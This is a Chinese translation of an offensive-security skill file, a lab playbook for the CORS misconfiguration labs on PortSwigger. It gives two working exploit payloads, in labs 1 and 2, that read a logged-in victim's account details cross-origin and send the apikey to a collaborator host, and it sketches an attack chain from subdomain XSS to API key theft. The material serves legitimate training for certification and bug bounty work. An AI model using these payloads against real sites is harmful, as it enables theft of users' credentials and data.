---
name: CORS Misconfiguration — Complete Deep Dive
title: CORS 配置错误 —— 完整深度剖析
description: 完整的 PortSwigger 深度剖析，包含针对每一种实验变体的精确 Payload，并涵盖零日技术
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [portswigger, deep-dive, exploitation, zero-day, lab-solutions]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/cors/SKILL.md
license: Apache-2.0（仓库 LICENSE）
author: 未署名（上游仓库）
---

# CORS 配置错误 —— 完整深度剖析

> **深度剖析实验手册** —— 覆盖每一种 PortSwigger 实验变体，包含精确 Payload、
> 绕过技术与零日扩展。难度：🟢 学徒 🟡 从业者 🔴 专家

## 使用场景
- 备考 BSCP（Burp Suite Certified Practitioner）认证
- 针对真实目标测试这些漏洞类别
- 漏洞赏金狩猎 —— 这些具体技术能发现真实漏洞
- 构建漏洞利用链

## 前置条件
- Burp Suite Professional（大多数场景 Community 版也可用）
- 已配置代理的浏览器
- 用于带外测试的 Burp Collaborator 或 interactsh


## 工作流程
### 阶段 1：侦察
- 识别输入向量、参数与应用行为。
### 阶段 2：利用
- 应用标准实验 Payload。
### 阶段 3：零日升级
- 对过滤器进行模糊测试、绕过 WAF，并与其他漏洞组合。

## 实验手册

### 实验 1：基础 Origin 反射 🟢 学徒
```html
<script>
fetch('https://TARGET/accountDetails',{credentials:'include',headers:{'Origin':'https://evil.com'}})
.then(r=>r.json())
.then(d=>fetch('https://COLLAB/?key='+d.apikey));
</script>
```
服务器在 `Access-Control-Allow-Origin` 中反射任意 Origin，且 `credentials: true`。
---

### 实验 2：信任 null Origin 🟡 从业者
```html
<iframe sandbox="allow-scripts allow-forms" srcdoc="<script>fetch('https://TARGET/accountDetails',{credentials:'include'}).then(r=>r.json()).then(d=>fetch('https://COLLAB/?'+d.apikey));</script>">
```
沙箱化 iframe 发送 `Origin: null`，服务器信任该值。
---

### 实验 3：信任不安全协议 🟡 从业者
寻找通过 HTTP 存在 XSS 的子域。CORS 信任 `*.target.com`（包括 HTTP）。攻击链：子域 XSS → CORS 绕过 → 窃取 API 密钥。
---


## 蓝队检测
- 监控访问日志中的异常 Payload。
- 在适用处实施严格的输入校验与参数化查询。
- 创建覆盖通用攻击模式的 WAF 规则。

## 零日研究方法论
当标准技术无效时：
1. **识别过滤器**：哪些字符/模式被拦截？
2. **研究绕过方法**：在 GitHub、Twitter、PortSwigger Research 上搜索新技术
3. **大量模糊测试**：使用 Burp Intruder 配合自定义字符集/标签列表
4. **串联漏洞**：将两个中危发现组合成一个严重发现
5. **检查编码层**：URL、HTML 实体、Unicode、双重编码、XML 实体


## 关键概念
| 概念 | 描述 |
|---------|-------------|
| PortSwigger 向量 | 针对各类漏洞的标准化方法。 |
| Payload 编码 | 修改 Payload 以绕过基础的字符串匹配型 WAF。 |


## 输出格式
```
漏洞深度剖析报告
==============================
目标向量：[端点]
绕过技术：[绕过原理说明]
使用的 Payload：[Payload]
影响说明：[影响]
```

## 🔵 蓝队
- 部署健壮的 WAF 规则以检测异常。
- 监控日志中的异常访问模式。

## 🛡️ 修复与缓解策略
- **输入校验：** 清洗并严格对所有输入进行类型检查。
- **最小权限：** 约束组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- [PortSwigger Web Security Academy](https://portswigger.net/web-security)
- [PortSwigger 全部实验](https://portswigger.net/web-security/all-labs)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/cors/SKILL.md)
> 作者：未署名（上游仓库）；许可证：Apache-2.0（仓库 LICENSE）
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
